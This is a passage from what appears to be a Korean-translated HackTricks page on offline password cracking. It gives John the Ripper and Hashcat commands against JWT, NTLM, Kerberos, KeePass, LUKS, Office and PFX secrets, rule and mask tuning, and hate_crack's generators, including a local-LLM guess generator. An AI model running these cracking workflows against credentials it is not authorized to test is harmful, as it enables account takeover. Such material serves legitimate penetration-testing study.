python crackjwt.py eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJkYXRhIjoie1widXNlcm5hbWVcIjpcImFkbWluXCIsXCJyb2xlXCI6XCJhZG1pblwifSJ9.8R-KVuXe66y_DXVOVgrEqZEoadjBnpZMNbLGhM8YdAc /usr/share/wordlists/rockyou.txt

#Bruteforce using john
python jwt2john.py eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJkYXRhIjoie1widXNlcm5hbWVcIjpcImFkbWluXCIsXCJyb2xlXCI6XCJhZG1pblwifSJ9.8R-KVuXe66y_DXVOVgrEqZEoadjBnpZMNbLGhM8YdAc > jwt.john
john jwt.john #It does not work with Kali-John
```

### <span class="translation-source-anchor" id="ntlm-cracking"></span>NTLM 해독

```bash
Format:USUARIO:ID:HASH_LM:HASH_NT:::
john --wordlist=/usr/share/wordlists/rockyou.txt --format=NT file_NTLM.hashes
hashcat -a 0 -m 1000 --username file_NTLM.hashes /usr/share/wordlists/rockyou.txt --potfile-path salida_NT.pot
```

### KeePass

```bash
sudo apt-get install -y kpcli #Install keepass tools like keepass2john
keepass2john file.kdbx > hash #The keepass is only using password
keepass2john -k <file-password> file.kdbx > hash # The keepass is also using a file as a needed credential
#The keepass can use a password and/or a file as credentials, if it is using both you need to provide them to keepass2john
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

### <span class="translation-source-anchor" id="keberoasting"></span>Kerberoasting

```bash
john --format=krb5tgs --wordlist=passwords_kerb.txt hashes.kerberoast
hashcat -m 13100 --force -a 0 hashes.kerberoast passwords_kerb.txt
./tgsrepcrack.py wordlist.txt 1-MSSQLSvc~sql01.medin.local~1433-MYDOMAIN.LOCAL.kirbi
```

### <span class="translation-source-anchor" id="lucks-image"></span>LUKS 이미지

#### <span class="translation-source-anchor" id="method-1"></span>방법 1

설치: [https://github.com/glv2/bruteforce-luks](https://github.com/glv2/bruteforce-luks)

```bash
bruteforce-luks -f ./list.txt ./backup.img
cryptsetup luksOpen backup.img mylucksopen
ls /dev/mapper/ #You should find here the image mylucksopen
mount /dev/mapper/mylucksopen /mnt
```

#### <span class="translation-source-anchor" id="method-2"></span>방법 2

```bash
cryptsetup luksDump backup.img #Check that the payload offset is set to 4096
dd if=backup.img of=luckshash bs=512 count=4097 #Payload offset +1
hashcat -m 14600 -a 0 luckshash  wordlists/rockyou.txt
cryptsetup luksOpen backup.img mylucksopen
ls /dev/mapper/ #You should find here the image mylucksopen
mount /dev/mapper/mylucksopen /mnt
```

LUKS 무차별 대입 공격에 관한 또 다른 튜토리얼: [http://blog.dclabs.com.br/2020/03/bruteforcing-linux-disk-encription-luks.html?m=1](http://blog.dclabs.com.br/2020/03/bruteforcing-linux-disk-encription-luks.html?m=1)

### MySQL

```bash
#John hash format
<USERNAME>:$mysqlna$<CHALLENGE>*<RESPONSE>
dbuser:$mysqlna$112233445566778899aabbccddeeff1122334455*73def07da6fba5dcc1b19c918dbd998e0d1f3f9d
```

### <span class="translation-source-anchor" id="pgpgpg-private-key"></span>PGP/GPG 개인 키

```bash
gpg2john private_pgp.key #This will generate the hash and save it in a file
john --wordlist=/usr/share/wordlists/rockyou.txt ./hash
```

### Cisco

<figure><img src="../images/image (663).png" alt=""><figcaption></figcaption></figure>

### <span class="translation-source-anchor" id="dpapi-master-key"></span>DPAPI 마스터 키

[https://github.com/openwall/john/blob/bleeding-jumbo/run/DPAPImk2john.py](https://github.com/openwall/john/blob/bleeding-jumbo/run/DPAPImk2john.py)를 사용한 다음 john을 실행하세요

### <span class="translation-source-anchor" id="open-office-pwd-protected-column"></span>암호로 보호된 Open Office 열

암호로 보호된 열이 포함된 xlsx 파일이 있다면 다음과 같이 보호를 해제할 수 있습니다:

- **Google Drive에 업로드하면** 암호가 자동으로 제거됩니다
- **수동으로** **제거**하려면:

```bash
unzip file.xlsx
grep -R "sheetProtection" ./*
# Find something like: <sheetProtection algorithmName="SHA-512"
hashValue="hFq32ZstMEekuneGzHEfxeBZh3hnmO9nvv8qVHV8Ux+t+39/22E3pfr8aSuXISfrRV9UVfNEzidgv+Uvf8C5Tg" saltValue="U9oZfaVCkz5jWdhs9AA8nA" spinCount="100000" sheet="1" objects="1" scenarios="1"/>
# Remove that line and rezip the file
zip -r file.xls .
```

### <span class="translation-source-anchor" id="pfx-certificates"></span>PFX 인증서

```bash
# From https://github.com/Ridter/p12tool
./p12tool crack -c staff.pfx -f /usr/share/wordlists/rockyou.txt
# From https://github.com/crackpkcs12/crackpkcs12
crackpkcs12 -d /usr/share/wordlists/rockyou.txt ./cert.pfx
```

## <span class="translation-source-anchor" id="tools"></span>도구

**해시 예시:** [https://openwall.info/wiki/john/sample-hashes](https://openwall.info/wiki/john/sample-hashes)

### <span class="translation-source-anchor" id="hash-identifier"></span>해시 식별자

```bash
hash-identifier
> <HASH>
```

### <span class="translation-source-anchor" id="wordlists-1"></span>단어 목록

- **Rockyou**
- [**Probable-Wordlists**](https://github.com/berzerk0/Probable-Wordlists)
- [**가오나시**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/wordlists)
- [**Seclists - 암호**](https://github.com/danielmiessler/SecLists/tree/master/Passwords)

### <span class="translation-source-anchor" id="wordlist-generation-tools"></span>**단어 목록 생성 도구**

- [**kwprocessor**](https://github.com/hashcat/kwprocessor): 기본 문자, 키맵 및 경로를 구성할 수 있는 고급 키보드 입력 패턴 생성기.

```bash
kwp64.exe basechars\custom.base keymaps\uk.keymap routes\2-to-10-max-3-direction-changes.route -o D:\Tools\keywalk.txt
```

### <span class="translation-source-anchor" id="john-mutation"></span>John 변형

_**/etc/john/john.conf**_ 를 읽고 설정하세요

```bash
john --wordlist=words.txt --rules --stdout > w_mutated.txt
john --wordlist=words.txt --rules=all --stdout > w_mutated.txt #Apply all rules
```

### Hashcat

#### <span class="translation-source-anchor" id="hashcat-attacks"></span>Hashcat 공격

- **단어 목록 공격** (`-a 0`) 및 규칙 사용

**Hashcat**에는 이미 **규칙이 들어 있는 폴더**가 포함되어 있지만, [**여기에서 다른 유용한 규칙을**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/rules) 찾을 수도 있습니다.

```
hashcat.exe -a 0 -m 1000 C:\Temp\ntlm.txt .\rockyou.txt -r rules\best64.rule
```

#### <span class="translation-source-anchor" id="explain-and-profile-rule-files"></span>규칙 파일 설명 및 프로파일링

Hashcat 규칙은 왼쪽에서 오른쪽으로 연산 코드를 실행합니다. 연산이 위치 0에서 적용될 때는 잘못 읽기 쉽습니다. `^e ^h ^t`는 `e`를 앞에 붙인 다음 `h`, 이어서 `t`를 붙이므로 `password`를 `thepassword`로 바꿉니다. 치환은 대소문자를 구분하는 바이트 비교이므로, `sa@` 같은 규칙은 대문자 `A`에는 아무런 효과가 없습니다. 익숙하지 않은 규칙은 GPU 시간을 들이기 전에 대표적인 소문자, 대문자 및 대소문자가 섞인 기본 단어를 대상으로 테스트하세요.<sup>[[6]](#references)[[9]](#references)</sup>

[HashcatRosetta](https://github.com/bandrel/HashcatRosetta)를 사용하면 모든 중간 후보를 확인하고 전체 규칙 파일의 연산 코드 분포를 요약할 수 있습니다. 정적 연산 코드 수를 통해 파일에서 주로 문자를 뒤에 붙이는지, 앞에 붙이는지, 치환하는지, 아니면 잘라 내는지 알 수 있습니다. 이 정보만으로 규칙이 암호를 찾아낼 것이라고 단정할 수는 없지만, 대상 집단에서 관찰된 암호 패턴에 맞는 규칙 세트를 선택하는 데 도움이 됩니다.<sup>[[6]](#references)[[9]](#references)</sup>

```bash
uv tool install git+https://github.com/bandrel/HashcatRosetta.git
hashcat-rosetta --explain '^e ^h ^t' --baseword password
hashcat-rosetta rules.rule --analyze-rules
```

#### <span class="translation-source-anchor" id="reduce-redundant-rules-with-debug-logs"></span>디버그 로그로 중복 규칙 줄이기

Hashcat 디버그 모드는 규칙 변환 내용을 일반 상태 및 결과 출력과 별도로 기록합니다. 모드 `4`는 `baseword:rule:candidate`를 기록하고, 모드 `5`는 원본 단어 목록을 덧붙입니다. 항상 `--debug-file`을 명시적으로 설정하세요. 그렇지 않으면 Hashcat은 프로필 디렉터리에서 `hashcat.debugfile`을 열며, stdout을 리디렉션하면 이러한 기록이 아니라 콘솔 스트림이 캡처됩니다. 디버그 파일은 추가 모드로 열리므로 새 측정을 시작하기 전에 기존 파일을 삭제하거나 교체하고, 일반 텍스트 기본 단어와 후보가 들어 있으므로 파일을 안전하게 보호하세요.<sup>[[7]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
rm -f debug.txt
hashcat -m 1000 -a 0 --debug-mode 5 --debug-file debug.txt \
  -r rules.rule hashes.txt wordlist.txt
hashcat-rosetta debug.txt --rules --metric candidates --top 25
hashcat-rosetta debug.txt --basewords --detail
hashcat-rosetta debug.txt --wordlists --detail
hashcat-rosetta debug.txt --export report.json --format json
```

`frequency`를 사용하면 가장 자주 적용되는 규칙을 찾고, `basewords`로는 서로 다른 입력의 범위를 측정하며, `candidates`로는 서로 다른 출력의 수를 셉니다. 후보 순위는 규칙이 자주 적용되더라도 많은 입력이 중복 후보로 합쳐질 수 있으므로, 규칙을 줄일 때 대개 가장 좋은 출발점입니다. 가치가 가장 높은 규칙을 더 작은 파일에 복사하고, 남은 해시를 대상으로 다시 실행한 다음 실행 간 보고서를 비교하세요. 모드 `5`에서는 각 원본 단어 목록이 유용한 기본 단어를 얼마나 제공하는지도 확인할 수 있습니다. 데이터에 콜론이 있어 자동 감지가 모호해지는 경우 `--debug-mode 4` 또는 `--debug-mode 5`로 파싱 모드를 지정하세요.<sup>[[6]](#references)[[9]](#references)</sup>

- **단어 목록 조합기** 공격

hashcat으로 **단어 목록 두 개를 하나로 조합**할 수 있습니다.\
목록 1에 **"hello"** 라는 단어가 있고 두 번째 목록에 **"world"** 와 **"earth"** 라는 단어가 각각 한 줄씩 있다고 가정해 보겠습니다. `helloworld`와 `helloearth`가 생성됩니다.

```bash
# This will combine 2 wordlists
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt

# Same attack as before but adding chars in the newly generated words
# In the previous example this will generate:
## hello-world!
## hello-earth!
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt -j $- -k $!
```

#### <span class="translation-source-anchor" id="grammar-driven-combinator-attacks-encrypted-office-example"></span>문법 기반 조합 공격(암호화된 Office 문서 예시)

암호가 길고 여러 문자 유형을 포함하더라도, 알려진 문법을 따른다면 **실질적인 검색 공간**은 작을 수 있습니다. 승인된 평가 중 입수한 암호화된 Office 문서의 경우, `office2john.py`로 암호 검증 레코드를 추출하면 온라인 잠금, 속도 제한 또는 MFA 없이 로컬에서 암호를 추측할 수 있습니다. 이 도구가 문서 암호화를 우회하는 것은 아닙니다.<sup>[[2]](#references)[[5]](#references)</sup>

John이 앞에 붙이는 파일 이름 필드를 제거해 Hashcat에 검증 값만 전달하세요:<sup>[[2]](#references)</sup>

```bash
python3 /path/to/office2john.py secrets.xlsx | sed 's/^[^:]*://' > office.hash
head -c 40 office.hash; echo
```

파일 확장자가 아니라 추출한 접두사에서 `-m`을 선택하세요. Hashcat은 `$office$*2007*`, `$office$*2010*`, `$office$*2013*`을 각각 모드 `9400`, `9500`, `9600`에 매핑합니다. 레거시 `$oldoffice$0/$1` 및 `$oldoffice$3/$4` 레코드는 각각 모드 `9700` 및 `9800`을 사용합니다.<sup>[[3]](#references)</sup>

비밀번호 재사용, 정책, 힌트 또는 사용자를 잘 아는 사람에게서 얻은 정보로 `<word><number><optional !><word>`와 같은 문법이 드러난다면, 독립적으로 열거할 수 있는 접두사를 왼쪽 사전으로 만드세요. 이 예에서는 `0`부터 `99`까지의 숫자를 테스트합니다. 평가에서 얻은 근거에 맞춰 범위와 변환 규칙을 바꾸세요.<sup>[[5]](#references)</sup>

```bash
while IFS= read -r word; do
  for number in $(seq 0 99); do
    printf '%s%s\n%s%s!\n' "$word" "$number" "$word" "$number"
  done
done < words.txt > wordsAndNumbers.txt
```

Hashcat 공격 모드 `1`은 오른쪽 사전의 모든 줄을 왼쪽 사전의 모든 줄에 덧붙입니다. 따라서 각각 `L`줄과 `R`줄을 포함하는 파일은 규칙을 적용하기 전에 `L × R`개의 후보를 생성합니다. 다음 명령은 레거시 `$oldoffice$3/$4` 레코드 전용입니다. 다른 Office 형식에는 모드를 변경하세요.<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

```bash
hashcat -m 9800 -a 1 office.hash wordsAndNumbers.txt english-88k-upper.txt
```

이 전처리 패턴은 오프라인에서 검증할 수 있는 다른 형식에도 적용됩니다. 명목상 전체 길이를 무차별 대입하는 대신, 한 구성 요소에서 그럴듯한 대문자화, 날짜, 구분자, 숫자 또는 문장 부호만 열거한 다음 나머지 구성 요소와 조합하세요.<sup>[[4]](#references)[[5]](#references)</sup>

- **마스크 공격** (`-a 3`)

```bash
# Mask attack with simple mask
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt ?u?l?l?l?l?l?l?l?d

hashcat --help #will show the charsets and are as follows
? | Charset
===+=========
l | abcdefghijklmnopqrstuvwxyz
u | ABCDEFGHIJKLMNOPQRSTUVWXYZ
d | 0123456789
h | 0123456789abcdef
H | 0123456789ABCDEF
s | !"#$%&'()*+,-./:;<=>?@[\]^_`{|}~
a | ?l?u?d?s
b | 0x00 - 0xff

# Mask attack declaring custom charset
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt -1 ?d?s ?u?l?l?l?l?l?l?l?1
## -1 ?d?s defines a custom charset (digits and specials).
## ?u?l?l?l?l?l?l?l?1 is the mask, where "?1" is the custom charset.

# Mask attack with variable password length
## Create a file called masks.hcmask with this content:
?d?s,?u?l?l?l?l?1
?d?s,?u?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?l?1
## Use it to crack the password
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt .\masks.hcmask
```

#### <span class="translation-source-anchor" id="validate-hcmask-files-before-a-run"></span>실행 전에 `.hcmask` 파일 검증하기

잘못된 줄은 유효한 마스크 사이에 섞여 놓칠 수 있으므로, 공격을 시작하기 전에 파일 전체와 예상 키 공간을 검증하세요. HashcatRosetta는 마스크가 하나라도 유효하지 않으면 오류가 있는 줄을 보고하고 0이 아닌 상태 코드를 반환하므로, 스크립트나 CI에서 이 검사를 사용할 수 있습니다.<sup>[[6]](#references)[[9]](#references)</sup>

```bash
hashcat-rosetta masks.hcmask --verify-masks
```

일반적인 CSV 또는 텍스트 파서로 마스크 파일을 정규화하지 마세요. Hashcat은 사용자 지정 문자 집합 `?1`부터 `?8`까지 지원하고, `#`이 첫 번째 바이트일 때만 주석으로 처리하며, `?` 토큰을 해석하기 전에 백슬래시 이스케이프를 한 번에 제거합니다. 따라서 `#` 앞의 선행 공백은 마스크 데이터이며, 이스케이프에 따라 시퀀스가 리터럴인지 문자 집합 토큰인지 달라질 수 있습니다.<sup>[[6]](#references)[[9]](#references)</sup>

- 단어 목록 + 마스크 (`-a 6`) / 마스크 + 단어 목록 (`-a 7`) 공격

```bash
# Mask numbers will be appended to each word in the wordlist
hashcat.exe -a 6 -m 1000 C:\Temp\ntlm.txt \wordlist.txt ?d?d?d?d

# Mask numbers will be prepended to each word in the wordlist
hashcat.exe -a 7 -m 1000 C:\Temp\ntlm.txt ?d?d?d?d \wordlist.txt
```

#### <span class="translation-source-anchor" id="target-trained-hashcat-passes-with-hate_crack"></span>hate_crack으로 대상 맞춤형 Hashcat 실행하기

[hate_crack](https://github.com/trustedsec/hate_crack)은 해시 파일을 준비하고 Hashcat 모드를 파악한 뒤 로컬에서 Hashcat 실행을 조율합니다. Hashcat은 별도로 설치해야 합니다. 서브모듈과 함께 복제하고 `make`를 실행한 다음 대화형 세션을 시작하세요. 예시 모드 `1000`은 NTLM용이며 보편적인 기본값은 아닙니다. 기존 복제본에서는 PCFG 및 PRINCE-LING 옵션을 사용하기 전에 `git submodule update --init --recursive`를 실행해야 합니다.<sup>[[13]](#references)[[14]](#references)</sup>

```bash
git clone --recurse-submodules https://github.com/trustedsec/hate_crack.git
cd hate_crack
make
hate_crack hashes.txt 1000
```

**복구한 평문에서 문법을 학습하세요.** 먼저 사전/규칙을 사용해 실행한 다음, 대상과 관련된 평문으로 `pcfg_cracker`를 학습시키세요. `config.json`에서 `pcfgRuleset`을 학습된 규칙 집합으로 설정하고 PCFG(메뉴 `20`)를 선택해 가능성 높은 구조를 Hashcat에 스트리밍하거나, PRINCE-LING(`21`)을 선택해 문법 기반 PRINCE 기본 목록을 만드세요. `pcfgMaxCandidates`와 `pcfgPrinceLingMaxCandidates`를 사용해 두 생성기의 범위를 제한하세요. hate_crack은 문법을 대신 학습해 주지 않습니다. PCFG는 기본 단어에 숫자와 기호를 붙이는 구조 등의 확률을 학습합니다. 이는 [조합기 예제](#grammar-driven-combinator-attacks-encrypted-office-example)에서 사용하는 고정 문법과 다릅니다.<sup>[[10]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
cd pcfg_cracker
python3 trainer.py -t ../target-plaintexts.txt -r TARGET
cd ..
# Set pcfgRuleset to TARGET in config.json, then select 20 or 21.
hate_crack hashes.txt 1000
```

**알려진 비밀번호에서 거꾸로 규칙을 추론합니다.** Spoonman(메뉴 `22`)은 현재 세션의 비어 있지 않은 `.out` 파일을 포함한 평문 코퍼스를 가져와, 소문자 문자로 된 기본 단어와 관측된 비밀번호를 재구성하는 Hashcat 규칙을 도출합니다. 코퍼스 내 비밀번호를 몇 개나 재현하는지에 따라 규칙의 순위를 매깁니다. 우선 상위 50% 커버리지 단계부터 시작하고, 추가 키스페이스가 정당화되는 경우에만 범위를 넓히세요. 변형이 아니라 누락된 어간 때문에 커버리지가 제한될 때는 도출한 기본 단어를 다른 관련 단어 목록과 결합하세요. Hashcat 규칙 하나에 사용할 수 있는 함수는 최대 31개이며, 위치 알파벳은 `0`–`35` 인덱스만 지정할 수 있습니다. 비밀번호를 인코딩할 수 없는 경우 Spoonman은 기본 단어를 그대로 사용하고 아무 작업도 하지 않는 규칙을 적용합니다. 매우 큰 코퍼스는 메모리 제한이 있는 카운터의 상한에 도달할 수 있으므로, 전체를 재구성했다고 가정하지 말고 보고된 커버리지를 확인하세요. 출력을 독립적으로 재사용하기 전에 [Hashcat 규칙 동작](#explain-and-profile-rule-files)을 참조하세요.<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

**사용 가능한 증거에 맞는 생성기를 선택하세요.** OMEN(`13`)은 비밀번호 목록으로 문자 전이 모델을 학습하고, `omenMaxCandidates`로 제한된 개수의 후보를 확률 순서대로 열거합니다. 대신 Markov 무차별 대입(`15`)은 현재 `.out` 파일에서 복구한 비밀번호나 선택한 목록으로 `.hcstat2` 테이블을 만들고, 지정된 길이 범위를 점진적으로 시험할 수 있습니다. 표적에 관한 정보가 비밀번호가 아닌 산문이라면 N-gram(`16`)은 gzip 입력을 포함한 코퍼스를 `ngramX.bin`에 입력합니다. 기본 그룹 크기는 3입니다. 이들은 동일한 후보 목록을 세 벌 만드는 방식이 아니라 서로 대안인 방법입니다.<sup>[[11]](#references)[[13]](#references)[[14]](#references)</sup>

**작고 그럴듯한 후보 풀만 확장하세요.** Permutation(`17`)은 입력 단어의 모든 문자를 재배열하므로, 8자 단어 하나만으로도 `8!`개의 순열이 생성됩니다. Combipow(`19`)는 짧은 암호 문구 단어 풀에서 비어 있지 않은 부분집합 조합을 출력합니다. `-s`는 공백을 삽입하며, 이 도구는 입력 줄이 63개를 넘으면 거부합니다. Combinator(`6`)는 `--sepFill`을 사용해 여러 단어 목록을 구분자로 연결할 수 있습니다. 일반적인 두 목록 연결은 위의 [Hashcat 기본 조합기](#hashcat-attacks)로 처리할 수 있습니다.<sup>[[13]](#references)[[14]](#references)</sup>

**피드백 공격에는 예산을 설정하세요.** Fingerprint(`5`)는 매 라운드마다 전체 코퍼스를 다시 확장하는 대신, 새로 복구한 비밀번호를 조각 길이를 늘려 가며 반복적으로 확장합니다. 조합 키스페이스 임계값을 넘으면 규모가 지나치게 큰 `-a 1` 패스는 건너뜁니다. Hybrid(`7`)는 더 폭넓은 `?a` 앞뒤 추가 마스크를 시도하기 전에 비용이 적게 드는 `?s?d` 장식을 먼저 시도하며, `hcatHybridMaxRuntime`이 실행 시간을 제한합니다. 하이브리드 패스의 비용은 단어 목록 크기에 마스크 공간을 곱한 값이므로, 큰 목록에 폭넓은 마스크를 적용하면 초기 패스보다 비용이 훨씬 커질 수 있습니다.<sup>[[13]](#references)[[14]](#references)</sup>

**로컬 LLM을 사용해 복구한 비밀번호에서 후보를 생성하세요.** 초기 패스에서 비어 있지 않은 `<hashfile>.out` 파일이 생성되면, hate_crack의 LLM 공격(주 메뉴 `12`, **복구된 비밀번호** 하위 메뉴 `3`)은 표적에 특화된 기본 단어, 연도, 접미사, 대소문자 패턴을 추론한 다음 새 후보를 Hashcat에 전달할 수 있습니다. 작은 코퍼스의 경우 복구한 평문을 모델 프롬프트에 포함할 수 있지만, 큰 코퍼스는 대신 통계 요약으로 변환합니다. 이를 통해 위의 고정된 [규칙](#explain-and-profile-rule-files)이나 [마스크](#hashcat-attacks)를 그대로 재생하는 데 그치지 않고 관측된 패턴을 일반화합니다.<sup>[[13]](#references)[[14]](#references)</sup>

이미 제공 중인 로컬 Ollama 모델을 hate_crack의 `.env`에서 설정하세요. 모델은 자동으로 내려받지 않습니다. `OLLAMA_NO_CLOUD=true`는 클라우드 태그가 붙은 모델과 외부 엔드포인트 주소를 거부합니다. 엔드포인트가 localhost라는 사실만으로는 충분하지 않습니다. Ollama가 `-cloud` 모델을 원격으로 프록시할 수 있으며, 프롬프트에는 복구한 평문이나 코퍼스 통계가 포함될 수 있습니다. 이 설정은 사설 네트워크 엔드포인트를 허용하며 전송 프록시를 배제할 수 없으므로, 클라이언트 데이터를 보내기 전에 추론 경로를 확인하세요.<sup>[[13]](#references)[[14]](#references)[[15]](#references)</sup>

```dotenv
LLM_BACKEND=ollama
OLLAMA_HOST=localhost:11434
OLLAMA_MODEL=qwen3:4b-instruct
OLLAMA_NO_CLOUD=true
```

```bash
hate_crack hashes.txt 1000
# Select 12 (LLM Attack), then 3 (Cracked passwords).
```

더 큰 예산을 할당하기 전에 후보 생성량을 비용이 적은 규칙, 마스크, 표적 학습 패스와 비교하세요. 모델은 추측값을 생성하고, Hashcat은 여전히 이를 해시에 대조해 시험합니다.<sup>[[13]](#references)[[14]](#references)</sup>

#### <span class="translation-source-anchor" id="hashcat-modes"></span>Hashcat 모드

```bash
hashcat --example-hashes | grep -B1 -A2 "NTLM"
```

Linux 해시 크래킹 - /etc/shadow 파일

```
 500 | md5crypt $1$, MD5(Unix)                          | Operating-Systems
3200 | bcrypt $2*$, Blowfish(Unix)                      | Operating-Systems
7400 | sha256crypt $5$, SHA256(Unix)                    | Operating-Systems
1800 | sha512crypt $6$, SHA512(Unix)                    | Operating-Systems
```

Windows 해시 크래킹

```
3000 | LM                                               | Operating-Systems
1000 | NTLM                                             | Operating-Systems
```

일반적인 애플리케이션 해시 크래킹

```
  900 | MD4                                              | Raw Hash
    0 | MD5                                              | Raw Hash
 5100 | Half MD5                                         | Raw Hash
  100 | SHA1                                             | Raw Hash
10800 | SHA-384                                          | Raw Hash
 1400 | SHA-256                                          | Raw Hash
 1700 | SHA-512                                          | Raw Hash
```



## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [GoBruteforcer 내부 살펴보기: AI 생성 서버 기본 설정, 취약한 비밀번호, 암호화폐 중심 캠페인](https://research.checkpoint.com/2026/inside-gobruteforcer-ai-generated-server-defaults-weak-passwords-and-crypto-focused-campaigns/)
- [2] [John the Ripper `office2john.py` 변환기의 소스 코드](https://github.com/openwall/john/blob/bleeding-jumbo/run/office2john.py)
- [3] [Hashcat 예시 해시 및 Microsoft Office 모드](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [4] [Hashcat 조합 공격](https://hashcat.net/wiki/doku.php?id=combinator_attack)
- [5] [자격 증명 관리 계획](https://pentestpartners.com/security-blog/estate-planning-of-credentials)
- [6] [HashcatRosetta 저장소](https://github.com/bandrel/HashcatRosetta)
- [7] [Hashcat 디버그 파일 구현](https://github.com/hashcat/hashcat/blob/master/src/debugfile.c)
- [8] [Hashcat 명령줄 도움말](https://github.com/hashcat/hashcat/blob/master/docs/hashcat-help.md)
- [9] [HashcatRosetta: 비밀번호 크래킹의 로제타석 읽기](https://trustedsec.com/blog/hashcatrosetta-reading-the-rosetta-stone-of-password-cracking)
- [10] [PCFG Cracker 저장소 및 사용법](https://github.com/lakiw/pcfg_cracker)
- [11] [OMEN 저장소 및 사용자 가이드](https://github.com/RUB-SysSec/OMEN)
- [12] [Spoonman 최초 이슈 및 규칙 도출 설계](https://github.com/trustedsec/hate_crack/issues/169)
- [13] [hate_crack 저장소 및 공격 문서](https://github.com/trustedsec/hate_crack)
- [14] [hate_crack 2.0 이후의 새로운 기능](https://trustedsec.com/blog/whats-new-in-hate-crack-since-2-0)
- [15] [hate_crack LLM 대상 정책](https://github.com/trustedsec/hate_crack/blob/main/hate_crack/llm.py)
- [16] [bkcrack 사용법](https://github.com/kimci86/bkcrack/blob/master/readme.md)
- [17] [bkcrack 알려진 평문 튜토리얼](https://github.com/kimci86/bkcrack/blob/master/example/tutorial.md)
- [18] [BruteSpray 저장소 및 사용법](https://github.com/x90skysn3k/brutespray)
- [19] [bruter 저장소 및 사용법](https://github.com/vflame6/bruter)
- [20] [Cobalt Strike 사용자 가이드: 팀 서버 시작하기](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/welcome_starting-cs-team-server.htm)
- [21] [Neo4j 구성 설정: `dbms.security.auth_max_failed_attempts` 및 `dbms.security.auth_lock_time`](https://neo4j.com/docs/operations-manual/current/configuration/configuration-settings/#config_dbms.security.auth_max_failed_attempts)
- [22] [Vault 사용자 잠금](https://developer.hashicorp.com/vault/docs/concepts/user-lockout)
{{#include ../banners/hacktricks-training.md}}
